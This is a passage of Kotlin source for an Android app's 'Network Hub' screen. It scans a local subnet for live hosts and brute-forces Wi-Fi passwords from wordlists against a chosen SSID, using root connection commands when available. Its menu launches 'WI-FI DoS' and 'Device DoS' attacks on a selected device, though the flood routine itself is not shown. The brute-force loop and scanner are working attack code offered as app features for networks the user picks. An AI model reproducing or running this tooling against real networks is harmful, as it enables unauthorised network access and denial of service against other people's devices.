                    val old = hosts[ip]!!
                    if (old.subtitle.isBlank()) {
                        hosts[ip] = old.copy(subtitle = "MAC $mac")
                    }
                }
            }
            withContext(Dispatchers.Main) {
                lanHosts.clear()
                lanHosts.addAll(hosts.values.sortedWith(compareByDescending<HubLanHost> { it.isGateway }.thenBy { it.ip }))
            }

            val subnet = self?.substringBeforeLast('.') ?: gateway?.substringBeforeLast('.')
            if (subnet != null) {
                coroutineScope {
                    val jobs = (1..254).map { i ->
                        async(Dispatchers.IO) {
                            val ip = "$subnet.$i"
                            if (hosts.containsKey(ip)) return@async null
                            val alive = runCatching {
                                val addr = InetAddress.getByName(ip)
                                addr.isReachable(180) || quickPortOpen(ip, 80, 60) || quickPortOpen(ip, 443, 60) ||
                                    quickPortOpen(ip, 53, 40) || quickPortOpen(ip, 22, 40) || quickPortOpen(ip, 445, 40)
                            }.getOrDefault(false)
                            if (!alive) return@async null
                            val name = runCatching {
                                val c = InetAddress.getByName(ip).canonicalHostName
                                if (c != null && c != ip) c else null
                            }.getOrNull()
                            HubLanHost(
                                ip = ip,
                                title = name ?: ip,
                                subtitle = if (name != null) ip else "online",
                            )
                        }
                    }
                    jobs.chunked(32).forEach { chunk ->
                        if (!isActive) return@coroutineScope
                        val found = chunk.awaitAll().filterNotNull()
                        if (found.isNotEmpty()) {
                            found.forEach { hosts[it.ip] = it }
                            withContext(Dispatchers.Main) {
                                lanHosts.clear()
                                lanHosts.addAll(
                                    hosts.values.sortedWith(
                                        compareByDescending<HubLanHost> { it.isGateway }
                                            .thenBy { it.isSelf }
                                            .thenBy { it.ip.substringAfterLast('.').toIntOrNull() ?: 0 },
                                    ),
                                )
                            }
                        }
                    }
                }
            }
            readArpTable().forEach { (ip, mac) ->
                val old = hosts[ip]
                if (old != null && !old.subtitle.contains("MAC")) {
                    hosts[ip] = old.copy(subtitle = listOf(old.subtitle, "MAC $mac").filter { it.isNotBlank() }.joinToString(" · "))
                } else if (old == null) {
                    hosts[ip] = HubLanHost(ip, ip, "MAC $mac")
                }
            }
            withContext(Dispatchers.Main) {
                lanHosts.clear()
                lanHosts.addAll(
                    hosts.values
                        .filter { !it.isSelf }
                        .sortedWith(
                            compareByDescending<HubLanHost> { it.isGateway }
                                .thenBy { it.ip.substringAfterLast('.').toIntOrNull() ?: 0 },
                        ),
                )
                lanScanning = false
                appendLog("Devices found: ${lanHosts.size}")
            }
        }
    }

    fun startWifiBruteForce(network: HubWifiNetwork) {
        bruteForceJob?.cancel()
        sendLogs.clear()
        dialogStage = HubDialogStage.BruteForce
        val selectedGroups = passwordGroups.filter { it.selected }
        val ordered = selectedGroups
            .flatMap { it.allPasswords() }
            .filter { WifiBruteRules.isValidPassphrase(it) }
            .distinct()
        val totalSelected = selectedGroups.sumOf { it.allPasswords().size }
        val targetSsid = network.ssid.trim('"')
        appendLog("Starting Brute Force: $targetSsid")
        appendLog("Groups: ${selectedGroups.joinToString { it.name }}")
        appendLog("Passwords to try: ${ordered.size} (${totalSelected - ordered.size} skipped, invalid for WPA)")

        bruteForceJob = scope.launch(Dispatchers.IO) {
            val useRoot = runCatching { com.erikraft.tool.RootUtils.isRooted() }.getOrDefault(false)
            withContext(Dispatchers.Main) {
                appendLog(
                    if (useRoot) {
                        "Root mode: real connection test via `cmd wifi connect-network`"
                    } else {
                        "No root: using Android network suggestions (the system may refuse to auto-connect)"
                    }
                )
            }

            withContext(Dispatchers.Main) {
                appendLog("Preparing radio (leave target / clear old suggestions)...")
            }
            prepareRadioForBrute(context, wifiManager, targetSsid)

            if (isFullyConnectedToSsid(context, wifiManager, targetSsid)) {
                withContext(Dispatchers.Main) {
                    appendLog("Still on $targetSsid. Disconnect from this network in system Wi-Fi and retry.")
                    appendLog("Scan finished.")
                }
                return@launch
            }

            var tested = 0
            var inconclusive = 0
            for (index in ordered.indices) {
                if (!isActive) break
                val password = ordered[index]

                withContext(Dispatchers.Main) {
                    currentBrutePassword = password
                    appendLog("[${index + 1}/${ordered.size}] Testing: $password")
                }

                val verdict = testWifiPasswordDetailed(context, wifiManager, targetSsid, password, useRoot)
                tested++

                if (!isActive) break

                when (verdict) {
                    WifiPasswordVerdict.SUCCESS -> {
                        val found = password
                        withContext(Dispatchers.Main) {
                            currentBrutePassword = found
                            appendLog("SUCCESS! Password found: $found")
                            foundPassword = found
                            bruteForceSuccess = true
                            com.erikraft.tool.trackWifiBruteSuccess(context)
                            haptics.performHapticFeedback(
                                androidx.compose.ui.hapticfeedback.HapticFeedbackType.LongPress,
                            )
                        }
                        break
                    }

                    WifiPasswordVerdict.WRONG -> {
                        withContext(Dispatchers.Main) {
                            appendLog("Wrong password: $password")
                        }
                        settleAfterFailedAttempt(context, wifiManager, targetSsid)
                    }

                    WifiPasswordVerdict.INCONCLUSIVE -> {
                        inconclusive++
                        withContext(Dispatchers.Main) {
                            appendLog("Inconclusive: the system never attempted a connection for $password")
                        }
                        settleAfterFailedAttempt(context, wifiManager, targetSsid)
                    }
                }
            }
            if (isActive) {
                withContext(Dispatchers.Main) {
                    appendLog("Done: $tested tested, $inconclusive inconclusive.")
                    appendLog("Scan finished.")
                }
            }
        }
    }

    fun closeDialog() {
        udpSendJob?.cancel()
        bruteForceJob?.cancel()
        lanScanJob?.cancel()
        udpSendJob = null
        bruteForceJob = null
        lanScanJob = null
        dialogStage = null
        dialogNetwork = null
        countdown = 3
        launchedWifiSettings = false
        sendLogs.clear()
        bruteForceSuccess = false
        foundPassword = ""
        selectedTargetLabel = ""
        lanHosts.clear()
        lanScanning = false
    }

    fun startActiveNetworkTest(network: HubWifiNetwork, targetIp: String? = null, label: String = "") {
        udpSendJob?.cancel()
        udpSendJob = null
        lanScanJob?.cancel()
        dialogNetwork = network
        selectedTargetLabel = label
        dialogStage = HubDialogStage.Started
        launchedWifiSettings = false
        sendLogs.clear()
        udpSendJob = startContinuousUdpTest(network.ssid, targetIp)
    }

    LaunchedEffect(wifiPermissionsGranted, locationServicesEnabled) {
        if (wifiPermissionsGranted && !locationServicesEnabled) {
            showLocationServicesDialog = true
        }
    }

    DisposableEffect(lifecycleOwner, wifiPermissionsGranted) {
        val observer = LifecycleEventObserver { _, event ->
            if (event == Lifecycle.Event.ON_RESUME) {
                wifiPermissionsGranted = hasWifiPermissions()
                locationServicesEnabled = isLocationServicesEnabled()
                showLocationServicesDialog = wifiPermissionsGranted && !locationServicesEnabled
                refreshNetworks()

                val target = dialogNetwork
                if (launchedWifiSettings && dialogStage == HubDialogStage.WaitingConnection && target != null) {
                    val connected = currentSsid() == target.ssid
                    launchedWifiSettings = false
                    if (connected) {
                        dialogStage = HubDialogStage.Started
                        sendLogs.clear()
                        udpSendJob?.cancel()
                        udpSendJob = null
                        udpSendJob = startContinuousUdpTest(target.ssid)
                    } else {
                        dialogStage = HubDialogStage.Error
                    }
                }
            }
        }
        lifecycleOwner.lifecycle.addObserver(observer)
        onDispose { lifecycleOwner.lifecycle.removeObserver(observer) }
    }

    DisposableEffect(wifiPermissionsGranted, locationServicesEnabled, wifiManager) {
        refreshNetworks()
        val job = scope.launch {
            while (isActive) {
                if (wifiPermissionsGranted && locationServicesEnabled) refreshNetworks()
                delay(2500)
            }
        }
        onDispose { job.cancel() }
    }

    LaunchedEffect(dialogStage, countdown, dialogNetwork?.ssid) {
        if (dialogStage == HubDialogStage.Countdown && dialogNetwork != null) {
            if (countdown > 1) {
                delay(1000)
                countdown -= 1
            } else {
                delay(1000)
                dialogStage = HubDialogStage.WaitingConnection
                launchedWifiSettings = true
                context.startActivity(Intent(Settings.ACTION_WIFI_SETTINGS))
            }
        }
    }

    BlurHeaderBox(
        title = stringResource(R.string.network_hub_title),
        onBack = { navController.popBackStack() },
        accentColor = MaterialTheme.colorScheme.primary,
        actions = {
            DolphyIconButton(onClick = { showPasswordDialog = true }) {
                Icon(Icons.Filled.VpnKey, contentDescription = stringResource(R.string.wifi_brute_force_passwords), tint = MaterialTheme.colorScheme.primary)
            }
        },
    ) { headerPadding ->
        Column(
            modifier = Modifier
                .fillMaxSize()
                .navigationBarsPadding()
                .padding(horizontal = 16.dp, vertical = 12.dp),
            verticalArrangement = Arrangement.spacedBy(16.dp)
        ) {
            Spacer(modifier = Modifier.height(headerPadding))

            if (!wifiPermissionsGranted) {
                Surface(
                    modifier = Modifier.fillMaxWidth(),
                    shape = RoundedCornerShape(24.dp),
                    color = MaterialTheme.colorScheme.errorContainer
                ) {
                    Column(
                        modifier = Modifier.padding(18.dp),
                        verticalArrangement = Arrangement.spacedBy(10.dp)
                    ) {
                        Text(
                            text = stringResource(R.string.network_hub_need_location),
                            style = MaterialTheme.typography.bodyLarge,
                            color = MaterialTheme.colorScheme.onErrorContainer
                        )
                        com.erikraft.tool.AccentButton(onClick = {
                            wifiPermissionLauncher.launch(requiredWifiPermissions())
                        }) {
                            Text(stringResource(R.string.us_wifi_grant_location))
                        }
                    }
                }
            } else if (!locationServicesEnabled) {
                Surface(
                    modifier = Modifier.fillMaxWidth(),
                    shape = RoundedCornerShape(24.dp),
                    color = MaterialTheme.colorScheme.errorContainer
                ) {
                    Column(
                        modifier = Modifier.padding(18.dp),
                        verticalArrangement = Arrangement.spacedBy(10.dp)
                    ) {
                        Text(
                            text = stringResource(R.string.us_wifi_need_location_services),
                            style = MaterialTheme.typography.bodyLarge,
                            color = MaterialTheme.colorScheme.onErrorContainer
                        )
                        com.erikraft.tool.AccentButton(onClick = {
                            showLocationServicesDialog = false
                            context.startActivity(Intent(Settings.ACTION_LOCATION_SOURCE_SETTINGS))
                        }) {
                            Text(stringResource(R.string.us_wifi_enable_location_services))
                        }
                    }
                }
            }

            LazyColumn(
                modifier = Modifier
                    .fillMaxSize()
                    .padding(horizontal = 16.dp),
                verticalArrangement = Arrangement.spacedBy(M3SegmentedListItemSpacing),
                contentPadding = PaddingValues(bottom = 20.dp, top = 8.dp),
            ) {
                m3SegmentedItems(networks.toList()) { index, count, network ->
                    val active = network.isActive
                    val tint = if (active) MaterialTheme.colorScheme.primary else Color(0xFFD32F2F)
                    M3SegmentedListItem(
                        index = index,
                        count = count,
                        headline = network.ssid,
                        supporting = if (active) {
                            stringResource(R.string.network_hub_active_pinned)
                        } else {
                            "${network.frequencyMhz} MHz • ${network.level} dBm"
                        },
                        leadingIcon = Icons.Default.Wifi,
                        leadingIconTint = tint,
                        selected = active,
                        trailingContent = {
                            if (active) {
                                Icon(
                                    Icons.Filled.CheckCircle,
                                    null,
                                    tint = MaterialTheme.colorScheme.primary,
                                    modifier = Modifier.size(20.dp),
                                )
                            }
                        },
                        onClick = {
                            haptics.performHapticFeedback(
                                androidx.compose.ui.hapticfeedback.HapticFeedbackType.LongPress,
                            )
                            if (!wifiPermissionsGranted) {
                                wifiPermissionLauncher.launch(requiredWifiPermissions())
                            } else if (!locationServicesEnabled) {
                                showLocationServicesDialog = true
                            } else {
                                dialogNetwork = network
                                dialogStage = HubDialogStage.Menu
                            }
                        },
                    )
                }

                item {
                    Spacer(modifier = Modifier.height(180.dp))
                }
            }
        }
    }

    if (showLocationServicesDialog) {
        com.erikraft.tool.ExpressiveDialog(
            onDismissRequest = { showLocationServicesDialog = false },
            title = { Text(stringResource(R.string.us_wifi_location_services_disabled_title)) },
            text = { Text(stringResource(R.string.us_wifi_location_services_disabled_message)) },
            confirmButton = {
                com.erikraft.tool.AccentButton(onClick = {
                    showLocationServicesDialog = false
                    context.startActivity(Intent(Settings.ACTION_LOCATION_SOURCE_SETTINGS))
                }) {
                    Text(stringResource(R.string.us_wifi_enable_location_services))
                }
            },
            dismissButton = {
                com.erikraft.tool.AccentButton(onClick = { showLocationServicesDialog = false }) {
                    Text(stringResource(R.string.cancel))
                }
            }
        )
    }

    val currentDialogNetwork = dialogNetwork
    val currentDialogStage = dialogStage
    if (currentDialogNetwork != null && currentDialogStage != null) {
        Dialog(
            onDismissRequest = { closeDialog() },
            properties = DialogProperties(dismissOnClickOutside = false)
        ) {
            Surface(
                modifier = Modifier.fillMaxWidth(),
                shape = RoundedCornerShape(28.dp),
                color = MaterialTheme.colorScheme.surfaceContainerHighest,
                tonalElevation = 8.dp
            ) {
                when (currentDialogStage) {
                    HubDialogStage.Menu -> {
                        Column(
                            modifier = Modifier.padding(24.dp),
                            horizontalAlignment = Alignment.CenterHorizontally,
                            verticalArrangement = Arrangement.spacedBy(16.dp)
                        ) {
                            Text(
                                text = currentDialogNetwork.ssid,
                                style = MaterialTheme.typography.headlineSmall,
                                fontWeight = FontWeight.Bold,
                                color = MaterialTheme.colorScheme.onSurface
                            )

                            MaterialCard(
                                modifier = Modifier.fillMaxWidth(),
                                accentColor = MaterialTheme.colorScheme.primary,
                                cornerRadius = 12.dp,
                                contentPadding = 0.dp
                            ) {
                                SignalRow(
                                    title = "WI-FI DoS",
                                    description = stringResource(R.string.wifi_stress_test),
                                    icon = Icons.Default.FlashOn,
                                    accentColor = MaterialTheme.colorScheme.primary,
                                    onClick = {
                                        if (currentDialogNetwork.isActive) {
                                            startActiveNetworkTest(currentDialogNetwork)
                                        } else {
                                            dialogStage = HubDialogStage.Countdown
                                            countdown = 3
                                            launchedWifiSettings = false
                                            sendLogs.clear()
                                        }
                                    }
                                )
                            }

                            MaterialCard(
                                modifier = Modifier.fillMaxWidth(),
                                accentColor = Color(0xFFFF6D00),
                                cornerRadius = 12.dp,
                                contentPadding = 0.dp
                            ) {
                                SignalRow(
                                    title = "Device DoS",
                                    description = "DoS a specific device on the network",
                                    icon = Icons.Default.WifiOff,
                                    accentColor = Color(0xFFFF6D00),
                                    onClick = {
                                        dialogStage = HubDialogStage.SelectDevice
                                        startLanDeviceScan()
                                    }
                                )
                            }

                            MaterialCard(
                                modifier = Modifier.fillMaxWidth(),
                                accentColor = Color(0xFFF44336),
                                cornerRadius = 12.dp,
                                contentPadding = 0.dp
                            ) {
                                SignalRow(
                                    title = "Pass Brute",
                                    description = stringResource(R.string.wifi_password_brute),
                                    icon = Icons.Default.SettingsEthernet,
                                    accentColor = Color(0xFFF44336),
                                    onClick = {
                                        startWifiBruteForce(currentDialogNetwork)
                                    }
                                )
                            }

                            MaterialCard(
                                modifier = Modifier.fillMaxWidth(),
                                accentColor = Color(0xFF4CAF50),
                                cornerRadius = 12.dp,
                                contentPadding = 0.dp
                            ) {
                                SignalRow(
                                    title = stringResource(R.string.network_hub_admin_panel),
                                    description = stringResource(R.string.network_hub_admin_panel_desc),
                                    icon = Icons.Default.Shield,
                                    accentColor = Color(0xFF4CAF50),
                                    onClick = {
                                        dialogStage = HubDialogStage.AdminPanel
                                    }
                                )
                            }

                            com.erikraft.tool.AccentButton(onClick = { closeDialog() }, modifier = Modifier.fillMaxWidth()) {
                                Text(stringResource(R.string.cancel))
                            }
                        }
                    }

                    HubDialogStage.SelectDevice -> {
                        Column(
                            modifier = Modifier
                                .padding(20.dp)
                                .fillMaxWidth()
                                .heightIn(min = 280.dp, max = 520.dp),
                            verticalArrangement = Arrangement.spacedBy(12.dp)
                        ) {
                            Text(
                                text = "Device DoS",
                                style = MaterialTheme.typography.headlineSmall,
                                fontWeight = FontWeight.Bold,
                            )
                            Text(
                                text = "Select a device on network \"${currentDialogNetwork.ssid}\"",
                                style = MaterialTheme.typography.bodyMedium,
                                color = MaterialTheme.colorScheme.onSurfaceVariant,
                            )
                            if (lanScanning) {
                                Row(
                                    verticalAlignment = Alignment.CenterVertically,
                                    horizontalArrangement = Arrangement.spacedBy(10.dp),
                                ) {
                                    CircularProgressIndicator(modifier = Modifier.size(18.dp), strokeWidth = 2.dp)
                                    Text(
                                        "Scanning network… ${lanHosts.size}",
                                        style = MaterialTheme.typography.labelLarge,
                                        color = MaterialTheme.colorScheme.primary,
                                    )
                                }
                            } else {
                                Text(
                                    "Found: ${lanHosts.size}",
                                    style = MaterialTheme.typography.labelLarge,
                                    color = MaterialTheme.colorScheme.onSurfaceVariant,
                                )
                            }
                            Surface(
                                modifier = Modifier
                                    .fillMaxWidth()
                                    .weight(1f, fill = true)
                                    .heightIn(min = 160.dp, max = 340.dp),
                                shape = RoundedCornerShape(16.dp),
                                color = MaterialTheme.colorScheme.surfaceContainerHigh,
                            ) {
                                if (lanHosts.isEmpty() && !lanScanning) {
                                    Box(Modifier.fillMaxSize(), contentAlignment = Alignment.Center) {
                                        Text(
                                            "No devices found.\nConnect to this Wi‑Fi network.",
                                            textAlign = TextAlign.Center,
                                            color = MaterialTheme.colorScheme.onSurfaceVariant,
                                        )
                                    }
                                } else {
                                    LazyColumn(
                                        modifier = Modifier.fillMaxSize(),
                                        contentPadding = PaddingValues(8.dp),
                                        verticalArrangement = Arrangement.spacedBy(6.dp),
                                    ) {
                                        items(lanHosts.size) { index ->
                                            val host = lanHosts[index]
                                            Surface(
                                                onClick = {
                                                    startActiveNetworkTest(
                                                        currentDialogNetwork,
                                                        host.ip,
                                                        label = "${host.title} (${host.ip})",
                                                    )
                                                },
                                                shape = RoundedCornerShape(12.dp),
                                                color = if (host.isGateway) {
                                                    MaterialTheme.colorScheme.primaryContainer
                                                } else {
                                                    MaterialTheme.colorScheme.surface
                                                },
                                                modifier = Modifier.fillMaxWidth(),
                                            ) {
                                                Row(
                                                    Modifier
                                                        .fillMaxWidth()
                                                        .padding(horizontal = 14.dp, vertical = 12.dp),
                                                    verticalAlignment = Alignment.CenterVertically,
                                                    horizontalArrangement = Arrangement.SpaceBetween,
                                                ) {
                                                    Column(Modifier.weight(1f)) {
                                                        Text(
                                                            host.title,
                                                            style = MaterialTheme.typography.titleSmall,
                                                            fontWeight = FontWeight.SemiBold,
                                                        )
                                                        Text(
                                                            buildString {
                                                                append(host.ip)
                                                                if (host.subtitle.isNotBlank() && host.subtitle != host.ip) {
                                                                    append(" · ")
                                                                    append(host.subtitle)
                                                                }
                                                            },
                                                            style = MaterialTheme.typography.bodySmall,
                                                            color = MaterialTheme.colorScheme.onSurfaceVariant,
                                                        )
                                                    }
                                                    Icon(
                                                        Icons.Default.FlashOn,
                                                        contentDescription = null,
                                                        tint = if (host.isGateway) {
                                                            MaterialTheme.colorScheme.primary
                                                        } else {
                                                            Color(0xFFFF6D00)
                                                        },
                                                    )
                                                }
                                            }
                                        }
                                    }
                                }
                            }
                            Row(
                                Modifier.fillMaxWidth(),
                                horizontalArrangement = Arrangement.spacedBy(8.dp),
                            ) {
                                com.erikraft.tool.AccentButton(
                                    onClick = { dialogStage = HubDialogStage.Menu; lanScanJob?.cancel() },
                                    modifier = Modifier.weight(1f),
                                ) {
                                    Text(stringResource(R.string.cancel))
                                }
                                com.erikraft.tool.AccentButton(
                                    onClick = { startLanDeviceScan() },
                                    enabled = !lanScanning,
                                    modifier = Modifier.weight(1f),
                                ) {
                                    Text("Refresh")
                                }
                            }
                        }
                    }

                    HubDialogStage.Countdown -> {
                        Column(
                            modifier = Modifier.padding(24.dp),
                            horizontalAlignment = Alignment.CenterHorizontally,
                            verticalArrangement = Arrangement.spacedBy(16.dp)
                        ) {
                            Text(
                                text = stringResource(R.string.network_hub_select_network, currentDialogNetwork.ssid),
                                style = MaterialTheme.typography.titleLarge,
                                fontWeight = FontWeight.Bold,
                            )
                            Text(
                                text = countdown.toString(),
                                style = MaterialTheme.typography.displayLarge,
                                color = MaterialTheme.colorScheme.primary,
                                fontWeight = FontWeight.ExtraBold,
                            )
                            com.erikraft.tool.AccentButton(
                                onClick = { closeDialog() },
                                modifier = Modifier.fillMaxWidth()
                            ) {
                                Text(stringResource(R.string.cancel))
                            }
                        }
                    }

                    HubDialogStage.WaitingConnection -> {
                        Column(
                            modifier = Modifier.padding(24.dp),
                            horizontalAlignment = Alignment.CenterHorizontally,
                            verticalArrangement = Arrangement.spacedBy(16.dp)
                        ) {
                            CircularProgressIndicator()
                            Text(
                                text = stringResource(R.string.network_hub_waiting_title),
                                style = MaterialTheme.typography.headlineSmall,
                                fontWeight = FontWeight.Bold,
                            )
                            Text(
                                text = stringResource(R.string.network_hub_waiting_message, currentDialogNetwork.ssid),
                                style = MaterialTheme.typography.bodyLarge,
                                color = MaterialTheme.colorScheme.onSurfaceVariant,
                            )
                            com.erikraft.tool.AccentButton(
                                onClick = { closeDialog() },
                                modifier = Modifier.fillMaxWidth()
                            ) {
                                Text(stringResource(R.string.cancel))
                            }
                        }
                    }

                    HubDialogStage.Started, HubDialogStage.BruteForce -> {
                        Column(
                            modifier = Modifier.padding(24.dp),
                            verticalArrangement = Arrangement.spacedBy(16.dp)
                        ) {
                            Text(
                                text = if (currentDialogStage == HubDialogStage.Started)
                                    stringResource(R.string.network_hub_started_title)
                                    else stringResource(R.string.wifi_brute_force_active),
                                style = MaterialTheme.typography.headlineSmall,
                                fontWeight = FontWeight.Bold,
                            )

                            if (currentDialogStage == HubDialogStage.BruteForce) {
                                Text(
                                    text = stringResource(R.string.wifi_testing, currentBrutePassword),
                                    style = MaterialTheme.typography.titleMedium,
                                    color = MaterialTheme.colorScheme.primary,
                                    fontWeight = FontWeight.Bold
                                )
                                LinearProgressIndicator(
                                    modifier = Modifier.fillMaxWidth().height(4.dp).clip(RoundedCornerShape(2.dp)),
                                    color = MaterialTheme.colorScheme.primary
                                )
                            }

                            if (currentDialogStage == HubDialogStage.BruteForce && bruteForceSuccess) {
                                Column(
                                    modifier = Modifier.fillMaxWidth().padding(vertical = 8.dp),
                                    horizontalAlignment = Alignment.CenterHorizontally,
                                    verticalArrangement = Arrangement.spacedBy(16.dp)
                                ) {
                                    Icon(
                                        Icons.Filled.CheckCircle,
                                        null,
                                        tint = Color.Green,
                                        modifier = Modifier.size(64.dp)
                                    )
                                    Text(
                                        text = stringResource(R.string.wifi_bruteforce_successful),
                                        style = MaterialTheme.typography.headlineSmall,
                                        color = Color.Green,
                                        fontWeight = FontWeight.Bold
                                    )
                                    Surface(
                                        color = Color.Black.copy(alpha = 0.8f),
                                        shape = RoundedCornerShape(12.dp),
                                        modifier = Modifier.fillMaxWidth()
                                    ) {
                                        Column(
                                            modifier = Modifier.padding(16.dp),
                                            horizontalAlignment = Alignment.CenterHorizontally
                                        ) {
                                        Text(
                                            text = stringResource(R.string.wifi_password_label),
                                                style = MaterialTheme.typography.labelMedium,
                                                color = Color.White.copy(alpha = 0.6f)
                                            )
                                            Text(
                                                text = foundPassword,
                                                style = MaterialTheme.typography.headlineMedium,
                                                fontWeight = FontWeight.ExtraBold,
                                                color = Color.Green,
                                                textAlign = TextAlign.Center
                                            )
                                        }
                                    }
                                }
                            } else {
                                Text(
                                    text = stringResource(R.string.network_hub_logs_title),
                                    style = MaterialTheme.typography.titleMedium,
                                    color = MaterialTheme.colorScheme.onSurfaceVariant,
                                )
                                if (sendLogs.isEmpty()) {
                                    Text(
                                        text = stringResource(R.string.network_hub_log_prepare),
                                        style = MaterialTheme.typography.bodyMedium,
                                        color = MaterialTheme.colorScheme.onSurfaceVariant,
                                    )
                                } else {
                                    Surface(
                                        modifier = Modifier
                                            .fillMaxWidth()
                                            .height(200.dp),
                                        shape = RoundedCornerShape(12.dp),
                                        color = Color.Black.copy(alpha = 0.8f)
                                    ) {
                                        LazyColumn(
                                            modifier = Modifier
                                                .fillMaxSize()
                                                .padding(12.dp),
                                            contentPadding = PaddingValues(4.dp),
                                            reverseLayout = true
                                        ) {
                                            items(sendLogs.size) { index ->
                                                Text(
                                                    text = sendLogs[sendLogs.size - 1 - index],
                                                    style = MaterialTheme.typography.bodyMedium,
                                                    color = if (currentDialogStage == HubDialogStage.BruteForce) Color.Green else Color(0xFFFF1744),
                                                    modifier = Modifier.padding(vertical = 2.dp)
                                                )
                                            }
                                        }
                                    }
                                }
                            }
                            com.erikraft.tool.AccentButton(
                                onClick = { closeDialog() },
                                modifier = Modifier.fillMaxWidth(),
                                colors = androidx.compose.material3.ButtonDefaults.filledTonalButtonColors(
                                    containerColor = MaterialTheme.colorScheme.primary,
                                    contentColor = MaterialTheme.colorScheme.onPrimary
                                )
                            ) {
                                Text(stringResource(R.string.cancel))
                            }
                        }
                    }

                    HubDialogStage.AdminPanel -> {
                        val gatewayIp = getGatewayIpAddress(context)
                        if (gatewayIp != null) {
                            Column(
                                modifier = Modifier
                                    .fillMaxWidth()
                                    .height(600.dp)
                                    .padding(0.dp)
                            ) {
                                Row(
                                    modifier = Modifier
                                        .fillMaxWidth()
                                        .padding(horizontal = 16.dp, vertical = 12.dp),
                                    verticalAlignment = Alignment.CenterVertically,
                                    horizontalArrangement = Arrangement.SpaceBetween
                                ) {
                                    Text(
                                        text = stringResource(R.string.network_hub_admin_panel),
                                        style = MaterialTheme.typography.titleLarge,
                                        fontWeight = FontWeight.Bold,
                                        color = MaterialTheme.colorScheme.onSurface
                                    )
                                    DolphyIconButton(onClick = {
                                        runCatching {
                                            context.startActivity(
                                                Intent(Intent.ACTION_VIEW, Uri.parse("http://$gatewayIp")),
                                            )
                                        }
                                    }) {
                                        Icon(Icons.Filled.OpenInNew, contentDescription = stringResource(R.string.open_externally), tint = MaterialTheme.colorScheme.onSurface)
                                    }
                                    DolphyIconButton(onClick = { closeDialog() }) {
                                        Icon(Icons.Filled.Close, contentDescription = null, tint = MaterialTheme.colorScheme.onSurface)
                                    }
                                }
                                AndroidView(
                                    factory = { ctx ->
                                        WebView(ctx).apply {
                                            settings.javaScriptEnabled = true
                                            settings.loadWithOverviewMode = true
                                            settings.useWideViewPort = true
                                            settings.builtInZoomControls = true
                                            settings.displayZoomControls = false
                                            settings.domStorageEnabled = true
                                            webViewClient = WebViewClient()
                                            loadUrl("http://$gatewayIp")
                                        }
                                    },
                                    modifier = Modifier.fillMaxSize()
                                )
                            }
                        } else {
                            Column(
                                modifier = Modifier.padding(24.dp),
                                horizontalAlignment = Alignment.CenterHorizontally,
                                verticalArrangement = Arrangement.spacedBy(16.dp)
                            ) {
                                Icon(
                                    imageVector = Icons.Filled.WifiOff,
                                    contentDescription = null,
                                    tint = MaterialTheme.colorScheme.error,
                                    modifier = Modifier.size(48.dp)
                                )
                                Text(
                                    text = "No Wi-Fi connection",
                                    style = MaterialTheme.typography.headlineSmall,
                                    fontWeight = FontWeight.Bold,
                                    color = MaterialTheme.colorScheme.error
                                )
                                Text(
                                    text = "Connect to a Wi-Fi network first",
                                    style = MaterialTheme.typography.bodyLarge,
                                    color = MaterialTheme.colorScheme.onSurfaceVariant
                                )
                                com.erikraft.tool.AccentButton(
                                    onClick = { closeDialog() },
                                    modifier = Modifier.fillMaxWidth()
                                ) {
                                    Text(stringResource(R.string.cancel))
                                }
                            }
                        }
                    }

                    HubDialogStage.Error -> {
                        Column(
                            modifier = Modifier.padding(24.dp),
                            horizontalAlignment = Alignment.CenterHorizontally,
                            verticalArrangement = Arrangement.spacedBy(16.dp)
                        ) {
                            Icon(
                                imageVector = Icons.Filled.Close,
                                contentDescription = null,
                                tint = MaterialTheme.colorScheme.error,
                                modifier = Modifier.size(48.dp)
                            )
                            Text(
                                text = stringResource(R.string.network_hub_error_title),
                                style = MaterialTheme.typography.headlineSmall,
                                fontWeight = FontWeight.Bold,
                                color = MaterialTheme.colorScheme.error,
                            )
                            Text(
                                text = stringResource(R.string.network_hub_error_message),
                                style = MaterialTheme.typography.bodyLarge,
                                color = MaterialTheme.colorScheme.onSurfaceVariant,
                            )
                            com.erikraft.tool.AccentButton(
                                onClick = { closeDialog() },
                                modifier = Modifier.fillMaxWidth()
                            ) {
                                Text(stringResource(R.string.cancel))
                            }
                        }
                    }
                }
            }
        }
    }

    if (showPasswordDialog) {
        BrutePasswordDialog(
            passwordGroups = passwordGroups,
            onImport = { fileImportLauncher.launch("text/plain") },
            onDismiss = { showPasswordDialog = false },
            onSave = { saveGroups(passwordGroups) }
        )
    }
}

private fun currentWifiSsid(wifiManager: WifiManager): String? {
    return try {
        val raw = wifiManager.connectionInfo?.ssid?.trim('"').orEmpty()
        if (raw.isEmpty() || raw == "<unknown ssid>") null else raw
    } catch (_: Exception) {
        null
    }
}


private fun isFullyConnectedToSsid(context: Context, wifiManager: WifiManager, cleanSsid: String): Boolean {
    return try {
        val info = wifiManager.connectionInfo
        val ssid = info?.ssid?.trim('"').orEmpty()
        if (ssid == cleanSsid && info?.supplicantState == SupplicantState.COMPLETED) return true
        // A network joined through a suggestion does not report COMPLETED on API 29+; the
        // active network's transport info is the signal that keeps updating.
        Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q && activeWifiSsid(context) == cleanSsid
    } catch (_: Exception) {
        false
    }
}

@androidx.annotation.RequiresApi(Build.VERSION_CODES.Q)
private fun activeWifiSsid(context: Context): String? {
    return try {
        val manager = context.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val caps = manager.getNetworkCapabilities(manager.activeNetwork) ?: return null
        if (!caps.hasTransport(NetworkCapabilities.TRANSPORT_WIFI)) return null
        val ssid = (caps.transportInfo as? WifiInfo)?.ssid?.trim('"').orEmpty()
        ssid.takeIf { it.isNotEmpty() && it != "<unknown ssid>" }
    } catch (_: Exception) {
        null
    }
}


private fun isBusyOnSsid(wifiManager: WifiManager, cleanSsid: String): Boolean {
    return try {
        val info = wifiManager.connectionInfo ?: return false
        val ssid = info.ssid?.trim('"').orEmpty()
        if (ssid != cleanSsid) return false
        when (info.supplicantState) {
            SupplicantState.COMPLETED,
            SupplicantState.ASSOCIATED,
            SupplicantState.ASSOCIATING,
            SupplicantState.AUTHENTICATING,
            SupplicantState.FOUR_WAY_HANDSHAKE,
            SupplicantState.GROUP_HANDSHAKE,
            -> true
            else -> false
        }
    } catch (_: Exception) {
        false
    }
}

// removeNetworkSuggestions() only removes the exact objects it is handed, so every suggestion
// this app registers is kept here until it is removed again.
private val appWifiSuggestions = Collections.synchronizedList(mutableListOf<WifiNetworkSuggestion>())

private fun rememberSuggestion(suggestion: WifiNetworkSuggestion) {
    appWifiSuggestions.add(suggestion)
}

